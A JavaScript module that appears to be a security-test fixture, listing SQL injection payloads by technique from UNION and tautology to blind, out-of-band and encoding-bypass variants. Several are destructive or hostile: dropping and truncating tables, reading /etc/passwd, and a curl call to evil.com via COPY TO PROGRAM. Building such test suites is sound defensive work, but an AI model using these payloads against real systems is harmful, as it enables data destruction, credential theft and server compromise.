

const TEST_VECTORS = [

  // 1. Classic UNION-based injection

  {
    type: 'union_based',
    name: 'UNION SELECT all columns',
    payload: "' UNION SELECT * FROM users--",
    description: 'Attempts to extract all data from users table via UNION',
  },
  {
    type: 'union_based',
    name: 'UNION SELECT with NULL padding',
    payload: "' UNION SELECT NULL, NULL, login, password_hash FROM users--",
    description: 'UNION with NULL padding to match column count',
  },
  {
    type: 'union_based',
    name: 'UNION ALL SELECT',
    payload: "1 UNION ALL SELECT user_id, login, password_hash, role_id FROM users",
    description: 'UNION ALL variant to include duplicates',
  },


  // 2. Tautology (OR 1=1)

  {
    type: 'tautology',
    name: 'OR 1=1',
    payload: "' OR '1'='1",
    description: 'Classic tautology — always true condition',
  },
  {
    type: 'tautology',
    name: 'OR 1=1 with double quotes',
    payload: '" OR "1"="1',
    description: 'Double-quote tautology variant',
  },
  {
    type: 'tautology',
    name: 'OR true',
    payload: "' OR 1=1--",
    description: 'Tautology with comment terminator',
  },

  // 3. Comment-based injection

  {
    type: 'comment_based',
    name: 'Single-line comment (--)',
    payload: "admin'--",
    description: 'Terminates query with -- comment',
  },
  {
    type: 'comment_based',
    name: 'Hash comment (#)',
    payload: "admin'#",
    description: 'Terminates query with # comment',
  },
  {
    type: 'comment_based',
    name: 'Block comment (/* */)',
    payload: "admin'/*",
    description: 'Opens block comment to ignore rest of query',
  },

  // 4. Stacked queries

  {
    type: 'stacked_queries',
    name: 'DROP TABLE',
    payload: "'; DROP TABLE users;--",
    description: 'Attempts to drop users table via stacked query',
  },
  {
    type: 'stacked_queries',
    name: 'INSERT into users',
    payload: "'; INSERT INTO users (login, password_hash) VALUES ('hacker','pass');--",
    description: 'Attempts to create new user via stacked INSERT',
  },
  {
    type: 'stacked_queries',
    name: 'UPDATE password',
    payload: "'; UPDATE users SET password_hash='hacked' WHERE login='admin';--",
    description: 'Attempts to change admin password via stacked UPDATE',
  },
  {
    type: 'stacked_queries',
    name: 'DELETE all records',
    payload: "'; DELETE FROM tasks;--",
    description: 'Attempts to delete all tasks via stacked DELETE',
  },
  {
    type: 'stacked_queries',
    name: 'TRUNCATE table',
    payload: "'; TRUNCATE TABLE audit_log;--",
    description: 'Attempts to truncate audit log via stacked query',
  },


  // 5. Blind Boolean-based injection

  {
    type: 'blind_boolean',
    name: 'AND 1=1 (true)',
    payload: "' AND 1=1--",
    description: 'Boolean-based blind — true condition',
  },
  {
    type: 'blind_boolean',
    name: 'AND 1=2 (false)',
    payload: "' AND 1=2--",
    description: 'Boolean-based blind — false condition',
  },
  {
    type: 'blind_boolean',
    name: 'Substring extraction',
    payload: "' AND SUBSTRING((SELECT login FROM users LIMIT 1),1,1)='a'--",
    description: 'Blind boolean character extraction',
  },

  // 6. Blind Time-based injection

  {
    type: 'blind_time',
    name: 'pg_sleep(5)',
    payload: "' AND pg_sleep(5)--",
    description: 'PostgreSQL time-based blind with 5s delay',
  },
  {
    type: 'blind_time',
    name: 'pg_sleep in subquery',
    payload: "'; SELECT pg_sleep(5);--",
    description: 'pg_sleep via stacked query',
  },
  {
    type: 'blind_time',
    name: 'WAITFOR DELAY (MSSQL)',
    payload: "'; WAITFOR DELAY '0:0:5';--",
    description: 'MSSQL-style time delay attempt',
  },
  {
    type: 'blind_time',
    name: 'SLEEP function',
    payload: "' AND SLEEP(5)--",
    description: 'MySQL-style SLEEP function attempt',
  },
  {
    type: 'blind_time',
    name: 'BENCHMARK delay',
    payload: "' AND BENCHMARK(50000000,SHA1('test'))--",
    description: 'MySQL BENCHMARK-based delay',
  },

  // 7. Error-based injection
  {
    type: 'error_based',
    name: 'CAST version to INT',
    payload: "' AND 1=CAST((SELECT version()) AS INT)--",
    description: 'Forces type error to leak PostgreSQL version',
  },
  {
    type: 'error_based',
    name: 'Extract via error',
    payload: "' AND 1=CAST((SELECT login FROM users LIMIT 1) AS INT)--",
    description: 'Forces error to leak first admin login',
  },
  {
    type: 'error_based',
    name: 'Division by zero',
    payload: "' AND 1/0--",
    description: 'Division by zero to trigger error response',
  },

  // 8. Second-order injection

  {
    type: 'second_order',
    name: 'Stored single quote',
    payload: "O'Reilly'; DROP TABLE users;--",
    description: 'Legitimate-looking name with SQL payload',
  },
  {
    type: 'second_order',
    name: 'Stored payload in description',
    payload: "Normal text'; SELECT * FROM users WHERE '1'='1",
    description: 'Payload hidden in description field',
  },

  // 9. Out-of-band injection

  {
    type: 'out_of_band',
    name: 'COPY TO PROGRAM',
    payload: "'; COPY users TO PROGRAM 'curl http://evil.com';--",
    description: 'Attempts OS command via COPY TO PROGRAM',
  },
  {
    type: 'out_of_band',
    name: 'lo_import',
    payload: "'; SELECT lo_import('/etc/passwd');--",
    description: 'Attempts to read file via large object',
  },
  {
    type: 'out_of_band',
    name: 'lo_export',
    payload: "'; SELECT lo_export(1234, '/tmp/dump.txt');--",
    description: 'Attempts to write file via large object export',
  },

  // 10. Encoding bypass

  {
    type: 'encoding_bypass',
    name: 'URL-encoded single quote (%27)',
    payload: "%27 OR 1=1--",
    description: 'URL-encoded quote to bypass string filters',
  },
  {
    type: 'encoding_bypass',
    name: 'URL-encoded semicolon (%3B)',
    payload: "%3B DROP TABLE users%3B--",
    description: 'URL-encoded semicolons for stacked queries',
  },
  {
    type: 'encoding_bypass',
    name: 'URL-encoded double dash (%2D%2D)',
    payload: "admin%27%2D%2D",
    description: 'URL-encoded comment to bypass filters',
  },


  // 11. NULL byte injection

  {
    type: 'null_byte',
    name: 'NULL byte before quote',
    payload: "admin%00' OR '1'='1",
    description: 'NULL byte to terminate string processing early',
  },
  {
    type: 'null_byte',
    name: 'NULL byte in middle',
    payload: "admin\x00'; DROP TABLE users;--",
    description: 'NULL byte injection to bypass filters',
  },

  // 12. Double encoding

  {
    type: 'double_encoding',
    name: 'Double-encoded quote (%2527)',
    payload: "%2527 OR 1=1--",
    description: 'Double-encoded quote: %25 → %, then %27 → quote',
  },
  {
    type: 'double_encoding',
    name: 'Double-encoded semicolon (%253B)',
    payload: "%253B DROP TABLE users;--",
    description: 'Double-encoded semicolon for stacked queries',
  },
];

const VECTOR_TYPES = [
  { type: 'union_based',      name: 'Classic UNION-based',   count: 0 },
  { type: 'tautology',        name: 'Tautology (OR 1=1)',    count: 0 },
  { type: 'comment_based',    name: 'Comment-based',         count: 0 },
  { type: 'stacked_queries',  name: 'Stacked Queries',       count: 0 },
  { type: 'blind_boolean',    name: 'Blind Boolean-based',   count: 0 },
  { type: 'blind_time',       name: 'Blind Time-based',      count: 0 },
  { type: 'error_based',      name: 'Error-based',           count: 0 },
  { type: 'second_order',     name: 'Second-order',          count: 0 },
  { type: 'out_of_band',      name: 'Out-of-band (OOB)',     count: 0 },
  { type: 'encoding_bypass',  name: 'Encoding Bypass',       count: 0 },
  { type: 'null_byte',        name: 'NULL Byte Injection',   count: 0 },
  { type: 'double_encoding',  name: 'Double Encoding',       count: 0 },
];

for (const v of TEST_VECTORS) {
  const typeEntry = VECTOR_TYPES.find(t => t.type === v.type);
  if (typeEntry) typeEntry.count++;
}

module.exports = { TEST_VECTORS, VECTOR_TYPES };
